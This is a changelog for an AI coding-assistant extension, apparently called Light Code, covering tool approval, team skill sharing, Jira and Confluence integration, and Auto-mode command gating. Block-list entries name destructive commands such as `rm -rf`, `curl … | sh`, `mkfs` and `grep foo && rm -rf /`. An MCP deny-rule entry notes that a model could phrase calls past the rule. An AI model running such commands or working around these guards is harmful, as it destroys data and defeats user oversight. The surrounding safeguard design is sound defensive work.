  as built-in tools and older skills. Ask it to "search all projects", name another project, or
  name a person, and it widens or changes the search for that request. The result says how many
  matches were left out.
- **Choose the default** in Settings → Project → Search scope: _This project_, _Only mine_ (what you
  wrote, in any project) or _Everything_. Saved per project.
- **The built-in help knows about the latest changes**: projects, labels, bucket saving, missing
  Python packages, approval progress, search without ripgrep, and search scope.

## 0.120.1

### Patch Changes

- Settings → Project now holds every name that decides how your work appears to the team: the author
  (which can now be changed here), the index name prefix, an optional fixed codebase index name, the
  team codebase aliases with "Attach alias to my existing index", and the Team skills panel. Each box
  saves on its own. The Search tab keeps the embedding model and indexing, and shows where the index is
  written.

## 0.120.0

### Minor Changes

- **Project name.** Settings → Project names this project; it is saved for this project only, on
  your machine. Blank uses the folder name.
- **Skills and tools say who wrote them and where they belong.** Every skill and Python tool saved
  now carries its author, project, version and the date and time of the save. Version goes up by one
  on each save. The Skills and Python tabs show them, and skills sent to the team keep their own
  author and project. "Label existing skills and tools" adds these to files that do not have them —
  existing files become version 1 — without replacing anything already there; approved tools stay
  approved.
- **Index names start with the project name** once one is set. "Move indexes to the project's
  names" copies your existing indexes to the new names inside the cluster — nothing is embedded
  again — and leaves the old ones in place. Indexing the codebase does this by itself too.
- **Choosing a bucket to publish skills or tools to now saves new ones there**, instead of in
  `.lightcode/skills` or `.lightcode/tools` with a copy uploaded. Ones already in the project keep
  working until you upload them.
- **Python tools that need packages you do not have are flagged.** The assistant is told before it
  uses such a tool, can offer to install them (always asking first, with the exact command shown),
  and the approval card offers an Install button.

## 0.119.1

### Patch Changes

- Approving Python tools now shows its progress: a spinner on the tool being checked, the others marked
  queued, and "Checking 2 of 5" with a progress bar. Each tool is loaded to make sure it runs, which
  takes a few seconds apiece, so the panel no longer sits still while that happens.

## 0.119.0

### Minor Changes

- **Jira writes can do what you ask.** Creating or updating an issue can now set the assignee
  ("me", a username, a name or an email), components, fix and affects versions, due date and parent,
  link other issues, and set **any other field by id** — custom fields included. It can attach files
  from the workspace and diagrams it draws, and show an image inline in the description with
  `!screenshot.png!`. A new `jira_project` tool lists a project's components, versions and the fields
  a new issue takes, with custom field ids and allowed values, so nothing has to be guessed. Reading
  an issue shows every field with a value and can look at attached images. Every write is still
  shown to you first, and a component, version or person Jira would refuse is named before you
  approve.

- **Search no longer depends on ripgrep being allowed to run.** On managed machines the ripgrep
  bundled with Light Code is often blocked, and the assistant would then ask to run `rg` itself.
  Light Code now checks that a ripgrep actually starts, falls back to the one VS Code ships for its
  own search, and if none will run, searches and lists files itself — honouring `.gitignore` the same
  way.

- **Python tool review shows highlighted source**, and pressing Approve or Approve all now says
  "Approving…" straight away, with each tool leaving the list as soon as it is done, instead of the
  panel sitting unchanged while every tool loads.

## 0.118.1

### Patch Changes

- The settings button in the chat header is now a cog wheel rather than three sliders.

## 0.118.0

### Minor Changes

- **Atlassian tab: Confluence, Jira and Bitbucket**, each in its own panel with its own site,
  personal access token, defaults and Test connection. Data Center / Server only.

  **Jira**: search by words or JQL, read an issue with its comments and available status moves,
  and create or update issues — including adding a comment and moving the status in one step.
  **Bitbucket**: list and read pull requests with reviewers, comments and the diff, read any file
  at any branch or commit, open a pull request, and comment. It cannot approve, merge or decline;
  those stay yours. Every write is shown to you first.

- **Confluence.** Settings → Atlassian → Confluence: your site address, a personal access token and an
  optional default space (plus a CA file if your site needs one). Test connection says who the
  token belongs to. Data Center / Server only. The token is kept in secure storage and never shown
  again.

  The assistant can then search pages, read them — including **the images on a page**, which it
  looks at directly when your model supports images, and attached diagrams, which it reads as
  their source — and create or update pages with attached files and **diagrams it draws**.
  **Replacing an image** is supported: attach one with the same name, and the page text can be left
  alone. Every write is shown to you first: an update as a diff against the page as it is now, a
  new page in full, and every attachment listed, with any that replaces an existing one marked.

- **Onboarding material.** A new `light_code_export_config` tool writes the same shareable JSON as
  Settings → Export — no secrets, approvals or identity in it, and every credential an importer
  must enter listed — so the assistant can attach it to an onboarding page. The built-in handbook
  now covers Confluence and setting a team up, so a guide it writes matches the product.

- **Collapsible settings.** Every settings tab is now a set of collapsible panels in your theme's
  colours, with your accent marking the open one. The part of each tab you usually come for starts
  open, and each panel remembers whether you left it open. Export and Import moved into Providers →
  "Share settings with your team".

## 0.117.1

### Patch Changes

- Delete did nothing on a Python tool listed under "Not loaded". The button set a confirmation
  that was only ever drawn in the Registered tools list, which a tool that did not load is never
  in. It now asks right there — and deletes the exact file you clicked. It used to delete
  `<tools folder>/<name>.py` whichever row was clicked, so for a second copy of a working tool it
  would have removed the working one instead.

- A copy that comes from a bucket folder is no longer offered Delete, because the next sync
  would bring it straight back. It offers **Decline** instead, which hides that version without
  deleting anything; a newer version published later comes back for review.

- Far fewer red lines in the Python tab. Every tool you published was synced back from the bucket
  beside the original and shown as a red "Not loaded" line — for a copy byte-for-byte identical to
  the tool already running. Identical copies are no longer listed; a copy that _differs_ still is,
  in grey rather than red, as are tools you declined. Red is kept for things that need attention.

- The bucket-folder checkbox that uploads new skills or tools for the team is now labelled
  **Publish new skills here** / **Publish new tools here**, instead of "Save new here".

## 0.117.0

### Minor Changes

- Team skills and shared tools now actually reach colleagues. Reported as "search team skills is
  dead, other people couldn't see the team skills". Four separate causes, each enough on its own:

  **Alias names with capitals or spaces silently failed.** OpenSearch only accepts lowercase, and
  names were stored exactly as typed — so `Team-Skills` could not be used at all, and a colleague
  who typed `team-skills` was using a different name. Names are now lowercased everywhere (configs
  already saved with capitals work without retyping), and an unusable name is refused when you
  save it, with the reason. Every machine still needs the same name.

  **Nothing said why team search was missing.** Settings → Skills → Team skills now has **Test
  team search**: it runs the assistant's own search and reports, for each name, whose skills this
  machine can see — or exactly which setting is missing (name, connection, embedding model, or a
  non-OpenSearch connection). Run it on a colleague's machine to see whether your skills reach it.

  **Check status showed green for a skill edited after it was sent.** It now compares the text in
  the team collection with the file: _indexed_, _changed since sent — send again_, or _not sent_.

  **Bucket folders were only read when someone pressed Sync.** A colleague's new skill or Python
  tool was uploaded instantly and then reached nobody until each person clicked Sync. Enabled
  bucket folders are now brought down automatically when the panel opens and every 15 minutes
  (`s3.syncMinutes` to change it). An unchanged folder costs one listing, nothing more. A synced
  Python tool now appears for approval straight away — it still will not run until approved.

- Tool documentation is intentionally _not_ sent to the team pool: a doc for a tool a colleague
  does not have would have their assistant calling something that does not exist. Tools are
  shared as tools, through a bucket folder marked "publish", and each machine documents what it
  can actually run once the tool is approved there.

## 0.116.0

### Minor Changes

- A new tool, `read_debug_session`, reads the active VS Code debug session for investigating a
  crash or unexpected behaviour: the call stack and local variables at the point it is paused,
  plus recent console output. It works for any language VS Code can debug — Python, Node.js, Go,
  and others — not just one, because it is built on the Debug Adapter Protocol every debugger
  speaks underneath rather than anything language-specific.

  Reading an arbitrary terminal's on-screen output was asked for alongside this and deliberately
  not built: VS Code has no API for it, only ways to send text to a terminal or capture output
  from a command started with shell integration, neither of which covers a terminal you typed
  into by hand.

  Read-only — it cannot step, continue, or set a breakpoint — and ordinarily advertised like the
  Excel/Outlook tools rather than hidden behind search. No settings toggle: it only ever answers
  for a debugger you personally started in this window, and goes through the same approval every
  tool that can see secrets already does.

  Not yet verified against a real Extension Host or a live debugger.

## 0.115.2

### Patch Changes

- The team-skills status check still showed "nothing authored on this machine yet" for someone
  whose skills live entirely in an S3-synced folder, right after a successful publish. It
  filtered out bucket-mirrored skills before checking, on the reasoning that "indexed" should
  mean "you authored it" — but publishing was never given that same restriction, so a
  bucket-sourced skill could be genuinely sent to the team collection and still be structurally
  invisible to its own status check. It now checks every currently loaded skill, matching exactly
  what "Send my skills to the team" sends. If publishing is later scoped to locally-authored
  skills only, this has to be narrowed the same way at the same time.

## 0.115.1

### Patch Changes

- The team-skills status dots (0.115.0) never showed green, even right after a successful
  publish. Every backend's `listPaths` reads a document's `path` field, never its `id` — and a
  team skill is written with two different values for those (`id` carries the publisher so two
  people's copies never collide; `path` is the name alone, shared by everyone's copy of that
  skill). The status check compared against `id`, a value nothing ever sends back, so it read as
  "not indexed" regardless of whether it was. Fixed to check against `path`, with a shared
  `teamSkillPath()` used on both the write and the read side so they cannot drift apart again.

- Added a checkmark icon next to a skill in the main Skills list when the last "Check status"
  run found it in the team index — so the status is visible where the skills themselves are
  listed, not only in the separate Team skills panel.

## 0.115.0

### Minor Changes

- Settings → Skills and Settings → Python now put the bucket ("S3") section, and "bring them in
  from another folder", right after the top of the tab instead of underneath the whole list — the
  same reasoning that put the Reindex row at the top of the Skills tab a while ago: a setting is
  findable only by someone who scrolls past everything above it first.

- A live view of which of your own skills currently have a matching document in the team
  collection, in Settings → Skills → Team skills. A "Check status" button lists every skill
  authored on this machine with a green dot (indexed) or red dot (not indexed) next to it — never
  color alone, the word is there too. Skills brought in from a bucket are left out on purpose:
  this answers "did _my_ publishing reach the collection", not "is a copy I merely hold present
  somewhere in it". It is a live check against the store each time you ask, not a memory of the
  last publish, so a skill edited since you last sent it will not still read as indexed.

## 0.114.0

### Minor Changes

- Skills stored in S3 could sync down only a fraction of what was actually in the bucket, reported
  from a team where the agent "doesn't see much" of them in the index.

  Bringing a bucket folder down capped how many raw objects it would look at before giving up, and
  a skill's own reference files (a picture, an `.xlsx` template) share its folder and its prefix —
  so with enough of them ahead of the `.md` files in key order, the cap could be spent entirely on
  pictures and templates before a single actual skill was ever seen. Nothing said this had
  happened; the sync just quietly reported "N updated" for a much smaller N than the bucket held,
  which reads as OpenSearch indexing being broken when the files never reached the machine to be
  indexed in the first place.

  The same sync also serves Python tools brought in from a bucket, so this covers both.

  Syncing now looks through far more of the raw listing to find the files that actually match,
  while still capping how many it brings down in one pass, and says so in the sync report when
  more exist than that pass allowed through.

- Verified the documentation-index pipeline that `search_docs` runs on (embedding and writing tool
  and skill entries to OpenSearch) separately, since it shares no code with the S3 sync above: it
  batches and writes every entry with no equivalent cap, so tool-doc indexing was not affected by
  the same class of bug.

## 0.113.0

### Minor Changes

- "Send my skills to the team" said publishing needed a search connection and an embedding model,
  reported from an office deployment where both were already configured.

  The message was true of four different causes and could not tell you which: never configured,
  the active connection deleted from under you, the embedder's provider profile gone stale, or the
  connection simply unreachable. All four produced the identical sentence, which reads as "you
  haven't set this up" even while looking at a filled-in Settings → Search panel — the model and
  dimensions stay saved when only the profile reference underneath them has gone bad, so the
  section looks complete and isn't.

  Publishing and clearing team skills now name the actual gap: no active connection, a connection
  that no longer exists, an unsaved embedder, a dead profile reference, or the specific error from
  trying to reach the connection.

## 0.112.1

### Patch Changes

- "Upload all existing Python tools" said there was no folder to copy from.

  Both that button and "bring them in from another folder" asked the Python runtime where the tools
  folder was — and the runtime only works that out _after_ it has decided the feature is switched
  on. With dynamic tools off, it had no answer, so the button reported there was nowhere to upload
  from while the files sat in the folder.

  Asking the runtime was the wrong question. Copying `.py` files in, or uploading them to a bucket,
  does not need Python switched on at all: the folder is a setting, and the files are on disk either
  way. Both now read it from configuration.

  The message when there genuinely is nowhere says what to do about it, and "that folder does not
  exist yet" is now distinguished from "that folder is empty" — only one of those means you are
  looking in the wrong place.

## 0.112.0

### Minor Changes

- Outlook `.msg` files are readable, and skills and tools can be brought in from an old folder.

  **`.msg`** was failing in the worst available way. It is a compound file, and with no case for it
  Light Code decoded it as UTF-8 — so it came back as pages of mojibake with fragments of the real
  subject buried in it, which a model reads as content and summarises confidently. `read_document`
  now returns the Subject, From, To, Cc, Sent time and attachment names above the body. No Outlook
  needed, on any platform, with no new dependency. Attachment contents are not included, and it says
  so rather than leaving you to infer it from a filename.

  **Bringing skills and tools in from another folder.** Changing where they live left everything
  behind, and turning a bucket on published only what you wrote _next_ — the automatic publish fires
  on a write, so a folder of twenty existing skills stayed invisible to your team for ever.
  Settings → Skills and Settings → Python now have "Bring them in from another folder", plus a
  one-off "Upload all existing … to the bucket".

  Nothing is moved and nothing is overwritten. The old folder is untouched, a name already present
  is skipped and named back to you, and the confirmation lists what will be copied rather than
  counting it. A copied Python tool arrives **unapproved** — approvals are recorded per folder, so
  you read it once here before it can run.

## 0.111.0

### Minor Changes

- A tool approval that cannot succeed now says so, in the row.

  Following the approval panel fix: "I am guessing last approval in the list only getting stuck"
  pointed at a second cause, and it is the more annoying one.

  A Python tool that **parses but fails to load** — a missing dependency, an import that raises —
  can never be approved, because recording an approval for it would have the registry certifying
  code that does not run. That is correct. It was also invisible: the row looked like every other
  one, the reason went into a notification that began "1 tool(s) approved" and scrolled past, and
  the only thing left to do was press Approve again and watch nothing happen.

  The reason is now shown in that tool's own row, in red, together with the fact that approving
  again will not help and that Decline will hide it. A dead end that looks like a button is worse
  than an error.

  **Also fixed:** the rows were keyed by tool name, and two folders can legitimately hold the same
  name — so two rows shared a key, which is a list that cannot update predictably as it shrinks.

## 0.110.0

### Minor Changes

- The tool approval panel goes away when you approve.

  Reported: clicking Approve showed "1 tool approved" and the panel stayed, with some tools coming
  back for approval again.

  **The cause was the same tool sitting in two folders** — which is normal, because that is how a
  bucket mirror sits beside the folder you write to. Each folder keeps its own record of what you
  approved, which is what makes approvals per-machine. So the second copy had no record and was
  listed as needing approval, while the Approve button records against the _first_ folder holding
  the file — the one already approved. Nothing changed, and the panel came back identical.

  It was a mistake about what to call it rather than about bookkeeping. "Needs approval" means _this
  cannot run until you read it_, and that is not true once another folder has claimed the name: the
  tool runs, from code you approved. The extra copy is shadowed, and is now reported that way — so
  it still appears in Settings → Python, where you can see there are two of them, and no longer
  blocks the chat.

  Nothing about what may run has changed. The copy that runs still has to match a hash you approved,
  a tool nothing else has claimed is still asked about, and a change to the file that actually runs
  is still refused.

  **Also fixed:** on Windows the same folder spelled two ways (`d:\proj` and `D:\proj`) was read
  twice, so every tool in it was listed twice and approving one reported two.

## 0.109.0

### Minor Changes

- The shell commands run in is now a setting you can see and change.

  **Settings → Approvals → "Shell commands run in".** It was config-file only, which is the same gap
  the command rules had: the mechanism shipped and nothing could reach it.

  It states **which shell is actually running** rather than only what is set — the setting is
  normally empty, because the default is the platform's, and "empty" tells you nothing about what
  your commands are going through. That was the whole of the Auto-mode fault: a claim about the
  shell that nobody could check. It also names the command-line tools this machine does not have,
  since that is what stops the assistant reaching for them.

  Choosing PowerShell warns you first rather than after a command stops working: `ls`, `sort`,
  `diff` and `where` are cmdlet aliases there, so `ls -la` and `head -5 file` begin to fail. That is
  why it is not the default.

## 0.108.0

### Minor Changes

- Auto mode now works as advertised on Windows.

  **It was telling the model the wrong shell.** Auto mode's instructions said "On Windows that is
  PowerShell unless it has been configured otherwise". It is **cmd.exe** — commands spawn through
  `%ComSpec%`, and nothing had ever configured it otherwise because there was no setting to do so.
  Measured: `Get-ChildItem` there returns "is not recognized as an internal or external command". So
  on the platform this is mainly used on, the mode's own guidance produced commands that could not
  run, and it kept producing them, because the prompt said to.

  **Its advice about cost was backwards.** It told the model to work in fewer, larger, chained
  commands because each is approved separately. That is right in Code mode and wrong in Auto: a
  command containing `&` can never be auto-approved, so chaining turns several free commands into
  one that stops and asks. The mode built to remove interruptions was instructing the model to
  create them. It now says the opposite, and says what to do when a command you expected to be free
  asks anyway.

  **And it named tools without checking they exist.** A machine with Git for Windows has `grep`,
  `sed` and `head`; a locked-down corporate build has none, and guidance naming them produces a run
  of "not recognized" errors that reads as the assistant being broken.

  All three are fixed the same way: the guidance is **generated** from the shell that will actually
  run and the tools really on PATH, rather than asserted. A test checks that every idiom it
  recommends is auto-approved, across four different machines — which is the only way the promise
  could break silently.

  **`commands.shell` lets you choose the shell**, which was always specified and never implemented.
  The default is deliberately unchanged: in PowerShell, `ls`, `sort`, `diff` and `where` are cmdlet
  aliases and fail on arguments like `ls -la` that work today, so nobody is moved without asking.

## 0.107.0

### Minor Changes

- Light Code can now answer questions about itself.

  Ask it "why does it keep asking me to approve git status", "where is the config file", "how do I
  turn Excel on", "how do I run something every morning" — and it reads its own handbook before
  answering instead of telling you what it half-remembers about products with similar names. Fifteen
  topics covering modes, approvals, providers and gateways, skills, Python tools, MCP, search,
  Excel and Outlook, schedules, agents, Jupyter, context and cost, checkpoints, appearance, and what
  to check when something is not working.

  **It works on a fresh install with nothing configured.** The obvious home was the documentation
  index, and that was the wrong one: it needs an embedder and a vector store, both off by default —
  a help system that only works once you have set up search is missing exactly when you are stuck
  setting things up. This is text in the bundle, matched by hand, reaching the model as a tool
  result where it costs nothing at the front of the prompt.

  **It is kept honest by a test rather than by discipline.** Every config key the handbook names is
  checked against the real schema, and every mode and settings tab against the real ones, so a
  rename breaks the build instead of leaving the assistant confidently telling you to set something
  that does nothing. A document that has drifted from the software is worse than no document,
  because you read it and stop looking.

  **And it says when it does not know** rather than returning the nearest thing it has.

## 0.106.0

### Minor Changes

- Auto mode stops asking about read-only commands, and you can see and change the list.

  **The safe-command list was written in Unix program names, and commands run through cmd.exe.**
  `execute_command` spawns with `shell: true`, which on Windows is `%ComSpec%` — so `type` and
  `findstr`, the two commonest read-only operations on the primary platform, were not on the list at
  all, and neither was anything else cmd provides. That is the same fault as the last release's, one
  level up: that one covered `python` and missed `py` and `python.exe`; this one covered `cat` and
  `grep` and missed the shell they would have to run in. The list is now 131 entries rather than 40 —
  cmd natives, the read-only `git` subcommands an agent actually reaches for, version flags, and the
  checkers that cannot rewrite what they check.

  The rule that decides an entry has not changed, and the near-misses are the interesting part:
  `eslint` and `ruff check` take `--fix`, so they can write through their own flags; `black` writes
  unless `--check` is given, so only that phrase is vouched for; `pytest` runs what it collects; and
  `git tag` lists with no argument and creates a ref with one, which a prefix cannot tell apart. A
  bare `date` is out too — in cmd it prompts and waits, so auto-approving it would hang the tool.

  **Settings → Approvals now shows both built-in lists in full** and lets you add your own, rather
  than describing them in a sentence. It also says whether the safe list is in force right now: it
  applies in Auto mode only, and the panel tells you when you are in a different mode instead of
  leaving you to wonder why a rule you can see is not being used.

  **The npm package's documentation is current with the release** — `light-code --guide` and the
  package README now cover driving Light Code from a Jupyter notebook, and the Outlook mail drafting
  added in the previous version.

## 0.105.0

### Minor Changes

- Five things from real use, and a new tool.

  **The `@` picker was blind to half of most codebases.** `vscode.workspace.findFiles` is ripgrep
  underneath, and ripgrep globs match case exactly — measured against the shipped `rg.exe`,
  `**/*app*` returns nothing for a file called `App.tsx`. So typing lowercase never found a
  PascalCase filename, which in a TypeScript or Python repository is most of it. Everything else
  about the feature had already decided this the other way: the ranking and the Node host's own
  walk both lowercase both sides. Typing a name containing `[`, `]`, `{`, `}`, `?` or `*` was also
  passed to a glob parser unescaped, so `@data[1].csv` matched nothing at all — the picker went
  empty exactly when you were being most specific. Both fixed, both pinned. There is no cache to
  clear; it was the pattern, not the index.

  **Python tools can now be published to a bucket.** The host half had always been there —
  a newly created tool is uploaded to whichever bucket folder is marked "Save new here" — but that
  checkbox was only ever rendered for skills, so no tools folder could carry the flag and the
  condition was unreachable. Tools came down from a bucket and never went back up, which looks
  exactly like syncing being broken rather than half of it being missing. The box is disabled with
  a reason on a read-only connection, rather than accepting a tick that does nothing.

  **Your own command rules are editable.** Both lists have been in the config schema and in the
  approval path since they were added, with nowhere to edit them — so the answer to "how do I stop
  it asking about _this_ command in Auto mode" was to hand-edit `config.json`, and nobody was told
  that either. Settings → Approvals now has both: commands that always ask (matched anywhere,
  optionally refused outright), and commands Auto mode may run unprompted (matched at the start).
  Each built-in list can be switched off. The safe list is still refused for anything that could be
  two commands, so `grep foo && rm -rf /` keeps asking whatever is on it.

  **`outlook_create_draft`.** Composes a message in the running Outlook — recipients, cc, bcc,
  subject, body, attachments, and images embedded in the body — and puts it on screen. It never
  sends: there is no send call in the worker at all, not behind a flag, and a test asserts that.
  The approval names every recipient and every file rather than counting them, and the draft is
  displayed rather than saved, so closing it is the way out.

  **Python tools can run inside a live Jupyter kernel.** Point a session at a kernel with
  `light-code --jupyter-kernel <connection file>` and tool calls execute _in that kernel_, so they
  see the session's own state — the dataframe already loaded, the model already fitted — through a
  `session` name and through `light_code.session`. The notebook names its own kernel
  (`from ipykernel import get_connection_file`) and nothing guesses: a kernel is the only thing
  that knows which kernel it is, and with two running a guess means executing inside the wrong
  notebook. Verified against a real kernel end to end, which is how two defects were found that no
  amount of reading would have shown.

## 0.104.0

### Minor Changes

- Auto mode stops asking about compiling Python. The safe-command list was written in bare Unix
  program names, so it covered `python -m py_compile` and none of the spellings Windows actually
  produces — the `py` launcher, an `.exe` suffix, or the interpreter inside a virtualenv, which is
  what this product's own Python tooling uses. A command's leading program is now reduced to a bare
  name before it is matched, so all of those are one entry rather than none. `compileall` joins
  `py_compile`, since compiling a project is the usual case.

  The safety argument is unchanged: the chain check still runs on the original command, so a
  metacharacter hiding in a program's path still refuses, and reaching the interpreter by path does
  not make running a script through it safe.

  Interpreter flags are skipped too, so `python -X utf8 -m py_compile app.py` is judged on the
  compile rather than stopping at the flag. `-X` cannot name code to run — the interpreter accepts
  keys it has never heard of, since they are data in `sys._xoptions` — so what decides remains
  `-c`, `-m` or a filename, and `python -X dev app.py` still asks.

## 0.103.2

### Patch Changes

- Carry Light Code to a machine that has Node and nothing else

  **`light-code --export-pkg [file]`** writes a single file you can copy anywhere. Run it with
  `node light-code-pkg` — no `npm install`, no `node_modules`, no network. The browser UI and the
  guide diagrams are inside it; ripgrep is the one exception, so search degrades with a clear message
  and everything else works.

  **`light-code --export-code [dir]`** writes the Node source it was built from, lockfile included,
  for working on it where this repository cannot be reached. `pnpm install --ignore-scripts && pnpm
build` there and you have the same bundle back.

  **Excel, Outlook and the mail index are available in the Node host again**, on your own machine.
  They were declined outright because a service account on a server has no route to anybody's
  desktop — which is still true, and only true of a server. Running it for yourself on Windows, they
  work exactly as they do in the extension. A shared server (`--server`) still declines them.

  The published bundle is now CommonJS at `dist/cli.cjs`, and the client assets are inside it rather
  than beside it.

## 0.103.1

### Patch Changes

- The skills and tool-doc collections are named in Settings

  Everyone publishes their skills to their own collection and an alias spans them — but nothing in
  Light Code ever said which collection yours was. Attaching an alias by hand, or matching what you
  see in the cluster against what Light Code writes, meant guessing.

  The Skills tab now says which collection this machine publishes into, and Settings → Search lists
  what skills and tool documentation resolve to beneath the index name that derives them. Read-only:
  `embedder.indexName` is still where all three are changed, and changing it moves all three.

## 0.103.0

### Minor Changes

- Auto mode stops asking about reading, and attachments queue mid-turn

  **Reading and compiling no longer interrupt you in Auto mode.** `ls`, `cat`, `sed -n`, `rg`, `wc`,
  `git status`/`log`/`diff`/`show`, `python -m py_compile`, `tsc --noEmit` and a few more run without
  a prompt — but only when the command contains no shell metacharacter at all, so `grep foo && rm -rf
/` is never one of them. Add your own with `commands.safe`; turn the built-ins off with
  `commands.builtinSafe: false`. Risky rules are checked first, so a command that trips one still
  asks. Every other mode is unchanged.

  `find` and `python yourscript.py` are deliberately not on the list: `find . -delete` needs no
  metacharacter, and running a script is running whatever is in it.

  **Fixed: attaching a file while the assistant was working.** The attach button was disabled during
  a turn, so only the text was queued — which looked exactly like the attachment being dropped.
  Pasting and dragging always worked; now the button does too.

## 0.102.0

### Minor Changes

- Risky commands always stop and ask

  Destructive commands now stop for approval whatever else is switched on — `rm -rf`, `--force`,
  `git reset --hard`, `git clean -fd`, `mkfs`, `DROP TABLE`, `curl … | sh`, `sudo`, `shutdown` and a
  few more. **This works before you configure anything**, because a protection you have to think of
  first arrives after the first accident.

  You can add your own in Settings' config as `commands.risky` — plain text matched anywhere in the
  command, with a reason that is shown in the prompt, and `refuse` for the handful you never want run
  from here at all. `commands.builtinRisky: false` turns the built-in list off.

  A risky command beats the "always allow" list and beats the auto-approve toggle, so a rule you add
  today covers a command you allowed last week. Matching is substrings rather than regular
  expressions: a regex typed into a settings box fails open when it is subtly wrong, and nothing
  tells you.

  Written for Auto mode, where most of the work arrives as commands, but it applies in every mode.

## 0.101.0

### Minor Changes

- A derived index name now includes who you are

  When you have not named an index yourself, Light Code derived one from the workspace path alone.
  Two colleagues who both clone to the same path — a standardised build, not an exotic one — derived
  the same name and wrote to the same index. Searches still attributed hits correctly, so nothing
  looked broken; it was simply slower and noisier for everyone, permanently.

  The derived name is now `light-code-<you>-<digest>`, which also makes a shared cluster's index list
  readable: you can tell whose is whose.

  **This renames your derived index, so the next index run re-embeds from scratch and the old index
  stays in the cluster until you delete it.** If you set `embedder.indexName` yourself, nothing
  changes. Aliases are untouched, so team search keeps working across the change.

## 0.100.0

### Minor Changes

- Approve synced Python tools from the chat, and undo a "no"

  Tools that arrive from the team's bucket now appear above the composer, and stay there until you
  deal with them — rather than sitting in a Settings tab nobody was looking at. Each row shows the
  source on request and approves on its own; **Review all** expands every source and then offers to
  approve the lot, so a bulk approval still means the code was on screen.

  **Decline** hides one without deleting anything. It records the exact source you said no to, so
  Settings → Python can restore it with nothing to download again, and a version your team publishes
  later comes back for review on its own.

  Tools that changed after you approved them are marked as changed rather than lumped in with new
  ones — that is the case worth reading carefully.

## 0.99.0

### Minor Changes

- Python tools can be shared with a team

  A bucket folder of Python tools is now read as well as written. Publish a tool and it joins the
  folder your team reads; a colleague's tool appears in your Python tab, where you read the source
  and approve it before it can run.

  Approval is per machine, and that is the point. Each folder keeps its own registry, so a tool
  synced from a bucket arrives **unapproved** and a tool that changes after you approved it stops
  loading until you have read the change. Publishing cannot cause code to run on anybody else's
  machine.

  Only your own folder is writable: a shared tool cannot be deleted from here, and the tab says so
  rather than offering a button that would be refused. Writing a tool of the same name is allowed
  and shadows the shared one, so you can fix a colleague's tool locally without editing everyone's
  copy.

  Previously the folder was synced and then ignored — the files arrived and nothing loaded them.

## 0.98.1

### Patch Changes

- 439027b: Exported search settings no longer carry the index names that identify you

  Sending a colleague your search setup is how they join a team skills pool — they need the store,
  the alias, and an embedding model of the same width. But `embedder.indexName` and the `retrieval`
  index names sit under the same settings, and everyone must publish to their _own_ collection.
  Exporting them pointed the importer at the exporter's index; the symptom was skills appearing to
  vanish when a colleague reindexed.

  Those three names are now left out of an export and preserved on an import, and the chooser says
  so beside the section. The aliases, the store and the embedding model still travel, because those
  are the parts that have to match.

## 0.98.0

### Minor Changes

- Delete a skill from its bucket, from the Skills tab

  Skills kept in an S3 bucket could only be removed in the bucket itself — the local mirror is a
  cache the next sync replaces, so there was nowhere in Light Code to do it. The Skills tab now
  offers **Delete from bucket** for a skill that came from a writable connection.

  It asks twice, and the confirmation lists the actual objects it will remove — including a folder
  skill's pictures and reference files — rather than a count. It removes exactly what was shown, so
  a file a colleague adds in between survives rather than being deleted unseen. The local copy goes
  with it, since the sync never deletes and the skill would otherwise load for ever after vanishing
  from the bucket.

  A read-only connection says so instead of offering a button that would fail. On a shared server
  this is admin-only.

## 0.97.0

### Minor Changes

- 75281cc: Calls an MCP server may never make

  Asked for in these terms: the assistant may fill a web form and click Next, but must not click the
  final submit — the person reviews and submits.

  Guidance alone cannot promise that, and a heuristic that tried to _recognise_ a submit button would
  be wrong often enough to be dangerous while sounding certain: plenty of forms submit from a `div`,
  or a button labelled Confirm, or the Enter key. So the rule is **declared, never inferred** — the
  same reasoning as the exact-match command allowlist and `--allow-host`. Where being wrong is
  expensive, the product does not get to be clever.

  On any MCP server:

      "deny": [{ "tools": ["click"], "contains": "submit", "reason": "You review and submit." }]

  Matched against the call's arguments as JSON, so it catches a selector, a visible label, an element
  id or a URL without the rule knowing which field that server uses. Substrings rather than patterns,
  because a regular expression typed into a settings box fails _open_ when it is subtly wrong and
  nothing says so.

  **Checked where the call leaves for the server** — not in the loop, and not in the approval gate.
  Both of those can be auto-approved, and a rule written to mean "never" must not be satisfiable by
  ticking a box. Read at call time, so an edit applies to the next call rather than after a restart.

  What it honestly is: a reliable guard against what the model would ordinarily do. What it is not: a
  defence against an adversary, since a determined model could phrase a call the rule does not match.
  The approval gate remains the thing that cannot be talked past, and this is written into the module
  rather than left for somebody to discover.

- 47890fc: Share settings with the team, reference files in skills, Excel authoring, and Auto mode

  - **Export and import settings by section.** Both buttons now open a chooser: on the way out it
    says what each section holds ("3 providers", "2 MCP servers") and who will have to enter which
    credentials; on the way in it shows what a colleague's file contains before anything changes.
    Approvals and per-project overrides are never shared.
  - **A skill can carry reference files** — a spreadsheet template, a starting config — kept beside
    it and described in it. `use_skill_file` copies one into the workspace to work on, leaving the
    skill's original untouched. The files themselves are never indexed.
  - **Excel can create and save workbooks, and manage sheets**: `excel_create_workbook`,
    `excel_save_workbook` and `excel_sheets` (list, add, rename, delete, copy, move). All three
    always ask, and deleting a sheet shows what is on it first.
  - **Auto mode**: the assistant works through the terminal by preference — reading, searching and
    making mechanical changes with commands — keeping the file tools for edits worth reading as a
    diff. Its shell edits are covered by the task checkpoint like any other.
  - Fixes a bug where writing the first skill with pictures into an empty skills folder failed.

## 0.96.0

### Minor Changes

- 526a24d: A skill's pictures can be seen in the Skills tab

  The screenshots a skill carries are shown where you would go to check them: Settings → Skills, on
  the skill itself. **Show** fetches one and renders it beneath the description.

  **On demand, not with the list.** The skill list carries file names; the bytes cross the bridge only
  when somebody opens one. Shipping every picture of every skill so a panel can print a row of names
  would be megabytes for something most people never look at.

  A `data:` URI rather than a path or a served file, because that is what the webview's policy allows
  — the same route the diagrams take. Already-fetched pictures are held above the tab, so closing and
  reopening Settings does not re-fetch what you just looked at.

  Both halves of a request are checked against what is on disk rather than trusted: the name must be
  a skill that exists, and the picture one that folder actually has. A name arriving in a message is
  supplied text, and joining it into a path unchecked is how a request for a screenshot becomes a
  request for a private key.

  Note what this does _not_ do: the picture is shown to **you**, not to the model. A tool result is
  text, so a skill's screenshots never reach it — what reaches it is the description written beside
  them, which is the whole reason that description is required to be prose.

- f1ec1fb: A skill can carry pictures, and they are findable by what they show

  Asked for with a concrete use: a screenshot of a form field, with what goes in it, kept so the
  assistant can use it later.

  `write_skill` takes `images` — a source path, a required `alt`, and an optional `description`. The
  files are copied in beside the skill and the skill becomes the `name/SKILL.md` folder layout, which
  is the layout §13 already reads and the only one with somewhere to put them. A skill that is
